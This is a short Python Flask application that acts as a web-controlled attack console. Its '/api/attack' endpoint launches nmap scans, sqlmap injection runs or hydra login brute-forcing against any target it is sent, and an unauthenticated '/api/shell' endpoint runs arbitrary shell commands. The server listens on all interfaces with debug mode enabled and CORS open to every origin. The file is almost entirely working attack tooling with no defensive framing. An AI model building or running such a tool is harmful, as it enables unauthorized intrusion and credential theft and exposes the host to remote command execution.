from flask import Flask, request, jsonify
from flask_cors import CORS
import requests
import threading
import socket
import subprocess
import os
import json

app = Flask(__name__)
CORS(app)

results = []

@app.route('/api/attack', methods=['POST'])
def attack():
    data = request.json
    target = data.get('target')
    attack_type = data.get('type')
    
    thread = threading.Thread(target=run_attack, args=(target, attack_type))
    thread.start()
    
    return jsonify({'status': 'started'})

def run_attack(target, attack_type):
    if attack_type == 'nmap':
        result = subprocess.run(['nmap', '-F', target], capture_output=True, text=True)
        results.append({'type': 'nmap', 'target': target, 'output': result.stdout})
    
    elif attack_type == 'sqlmap':
        result = subprocess.run(['sqlmap', '-u', f'{target}?id=1', '--batch'], capture_output=True, text=True)
        results.append({'type': 'sqlmap', 'target': target, 'output': result.stdout})
    
    elif attack_type == 'hydra':
        result = subprocess.run(['hydra', '-l', 'admin', '-P', 'passwords.txt', target, 'http-get'], capture_output=True, text=True)
        results.append({'type': 'hydra', 'target': target, 'output': result.stdout})

@app.route('/api/results', methods=['GET'])
def get_results():
    return jsonify(results)

@app.route('/api/shell', methods=['POST'])
def shell():
    cmd = request.json.get('cmd')
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    return jsonify({'output': result.stdout, 'error': result.stderr})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True)